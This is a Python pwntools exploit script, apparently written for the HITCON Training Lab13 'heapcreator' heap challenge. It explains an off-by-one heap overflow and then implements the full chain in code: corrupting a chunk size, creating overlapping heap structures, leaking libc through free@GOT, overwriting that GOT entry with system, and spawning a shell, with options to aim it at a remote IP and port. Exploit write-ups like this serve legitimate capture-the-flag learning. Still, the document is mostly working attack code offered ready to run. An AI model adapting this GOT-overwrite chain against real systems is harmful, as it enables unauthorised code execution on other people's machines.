#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
HITCON Training Lab13 - HeapCreator Exploit (AI-Enhanced Version)
================================================================================

Target Binary: heapcreator (64-bit ELF, x86-64)
Vulnerability Type: Heap Overflow (Off-by-One)
Architecture: x86-64 (64-bit Linux)

Binary Protections:
    RELRO:      Partial RELRO (GOT writable)
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)

Vulnerability Analysis:
    The edit_heap() function has an off-by-one overflow:
    read_input(heaparray[idx]->content, heaparray[idx]->size+1)

    This allows writing one extra byte, which can corrupt the next chunk's
    size field in heap metadata.

Exploitation Strategy:
    1. Create two heaps with specific sizes
    2. Use off-by-one overflow to corrupt heap 1's struct size
    3. Delete heap 1 to put corrupted chunk into fastbin
    4. Reallocate to get overlapping heap structures
    5. Overwrite content pointer to point to free@GOT
    6. Leak libc address via show_heap
    7. Overwrite free@GOT with system@libc
    8. Trigger system("/bin/sh") by deleting heap with "/bin/sh"

Memory Layout:
    heap struct: [size (8 bytes)] [content_ptr (8 bytes)]

    After overflow:
    heap0_content | heap1_struct (corrupted size=0x41)

    After reallocation:
    heap1_struct overlaps with old heap1_content
    We can overwrite heap1's content_ptr

Target:
    free@GOT: 0x602018
    libc: libc.so.6 (provided)

Author: AI Security Analysis
Date: 2026-05-10
================================================================================
"""

from pwn import *

# Context setup for 64-bit x86
context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'info'

# Configuration
BINARY_PATH = './heapcreator'
LIBC_PATH = './libc.so.6'


class HeapCreatorExploit:
    """Exploit class for HeapCreator heap overflow vulnerability"""

    def __init__(self, target=None, port=None, debug=False):
        """
        Initialize exploit

        Args:
            target: Remote host IP (None for local)
            port: Remote port (None for local)
            debug: Enable GDB debugging
        """
        self.target = target
        self.port = port
        self.debug = debug
        self.io = None
        self.elf = None
        self.libc = None
        self.libc_base = None

    def connect(self):
        """Establish connection to target"""
        self.elf = ELF(BINARY_PATH, checksec=False)

        if self.target and self.port:
            # Remote - use provided libc
            self.libc = ELF(LIBC_PATH, checksec=False)
            self.io = remote(self.target, self.port)
            log.info(f"Connected to {self.target}:{self.port}")
        else:
            # Local - use system libc for accurate offsets
            self.libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
            self.io = process(BINARY_PATH)
            log.info("Started local process (using system libc)")

            if self.debug:
                gdb.attach(self.io, '''
                    b *0x400a74
                    b *0x400c3a
                    c
                ''')

    def create(self, size, content):
        """
        Create a new heap

        Args:
            size: Size of heap content
            content: Heap content (bytes or str)
        """
        self.io.recvuntil(b":")
        self.io.sendline(b"1")
        self.io.recvuntil(b":")
        self.io.sendline(str(size).encode())
        self.io.recvuntil(b":")
        if isinstance(content, str):
            content = content.encode()
        self.io.sendline(content)
        log.info(f"Created heap with size {size}")

    def edit(self, idx, content):
        """
        Edit an existing heap (triggers overflow)

        Args:
            idx: Heap index (0-9)
            content: New content (can overflow)
        """
        self.io.recvuntil(b":")
        self.io.sendline(b"2")
        self.io.recvuntil(b":")
        self.io.sendline(str(idx).encode())
        self.io.recvuntil(b":")
        self.io.sendline(content)
        log.info(f"Edited heap {idx}")

    def show(self, idx):
        """
        Show heap content (used for leaking)

        Args:
            idx: Heap index (0-9)
        """
        self.io.recvuntil(b":")
        self.io.sendline(b"3")
        self.io.recvuntil(b":")
        self.io.sendline(str(idx).encode())
        log.info(f"Showing heap {idx}")

    def delete(self, idx):
        """
        Delete a heap

        Args:
            idx: Heap index (0-9)
        """
        self.io.recvuntil(b":")
        self.io.sendline(b"4")
        self.io.recvuntil(b":")
        self.io.sendline(str(idx).encode())
        log.info(f"Deleted heap {idx}")

    def exploit(self):
        """
        Execute the heap overflow exploit

        Exploitation Flow:
        1. Create heap 0 (size 0x18) and heap 1 (size 0x10)
        2. Overflow heap 0 to corrupt heap 1's struct size
        3. Delete heap 1 (corrupted chunk goes to fastbin)
        4. Create heap 1 with size 0x30 (reuses corrupted chunk)
        5. Write free@GOT address to heap 1's content pointer
        6. Show heap 1 to leak free address
        7. Calculate libc base and system address
        8. Edit heap 1 to write system to free@GOT
        9. Delete heap 0 (contains "/bin/sh") to get shell
        """
        log.info("=" * 60)
        log.info("Starting Heap Overflow Exploit")
        log.info("=" * 60)

        # Key addresses
        free_got = self.elf.got['free']
        log.info(f"free@GOT: {hex(free_got)}")

        # Step 1: Create two heaps
        # heap 0: size 0x18 -> chunk size 0x20
        # heap 1: size 0x10 -> chunk size 0x20
        log.info("Step 1: Creating initial heaps...")
        self.create(0x18, "dada")   # heap 0
        self.create(0x10, "ddaa")   # heap 1

        # Step 2: Overflow to corrupt heap 1's struct size
        # Payload: "/bin/sh\x00" + padding + corrupted size (0x41)
        log.info("Step 2: Triggering off-by-one overflow...")
        overflow_payload = b"/bin/sh\x00" + b"a" * 0x10 + b"\x41"
        self.edit(0, overflow_payload)

        # Step 3: Delete heap 1 to put corrupted chunk into fastbin
        log.info("Step 3: Deleting corrupted heap...")
        self.delete(1)

        # Step 4: Create heap 1 with size 0x30
        # This reuses the corrupted chunk
        # New heap 1's struct points to old heap 1's content
        # New heap 1's content points to old heap 1's struct
        log.info("Step 4: Reallocating to get overlapping structures...")
        # Payload: fake struct with free@GOT as content pointer
        fake_struct = p64(0) * 4 + p64(0x30) + p64(free_got)
        self.create(0x30, fake_struct)

        # Step 5: Leak libc address
        log.info("Step 5: Leaking libc address...")
        self.show(1)
        self.io.recvuntil(b"Content : ")
        data = self.io.recvuntil(b"Done !")

        # Parse leaked address
        free_addr = u64(data.split(b"\n")[0].ljust(8, b"\x00"))
        self.libc_base = free_addr - self.libc.symbols['free']
        system_addr = self.libc_base + self.libc.symbols['system']

        log.success(f"free@libc: {hex(free_addr)}")
        log.success(f"libc base: {hex(self.libc_base)}")
        log.success(f"system@libc: {hex(system_addr)}")

        # Step 6: Overwrite free@GOT with system
        log.info("Step 6: Overwriting free@GOT with system...")
        self.edit(1, p64(system_addr))

        # Step 7: Trigger shell
        # heap 0 contains "/bin/sh" at its content
        # delete(0) -> free(heap0->content) -> system("/bin/sh")
        log.info("Step 7: Triggering shell...")
        self.delete(0)

        # Wait for shell to start
        import time
        time.sleep(0.3)

        # Test shell
        self.io.sendline(b"id")
        time.sleep(0.2)

        log.success("Got shell! Sending commands...")
        return self.io

    def interactive(self):
        """Enter interactive mode"""
        self.io.interactive()


def main():
    """Main entry point"""
    import argparse

    parser = argparse.ArgumentParser(
        description='HeapCreator Heap Overflow Exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    Local exploitation:
        python3 exp_ai.py

    Remote exploitation:
        python3 exp_ai.py -t 192.168.1.1 -p 9999

    Debug mode:
        python3 exp_ai.py -d
        """
    )
    parser.add_argument('-t', '--target', help='Remote target IP')
    parser.add_argument('-p', '--port', type=int, help='Remote target port')
    parser.add_argument('-d', '--debug', action='store_true',
                        help='Enable GDB debugging')

    args = parser.parse_args()

    # Create and run exploit
    exploit = HeapCreatorExploit(
        target=args.target,
        port=args.port,
        debug=args.debug
    )

    try:
        exploit.connect()
        exploit.exploit()
        exploit.interactive()

    except KeyboardInterrupt:
        log.info("Exploit interrupted by user")
    except Exception as e:
        log.error(f"Exploit failed: {e}")
        raise


if __name__ == "__main__":
    main()
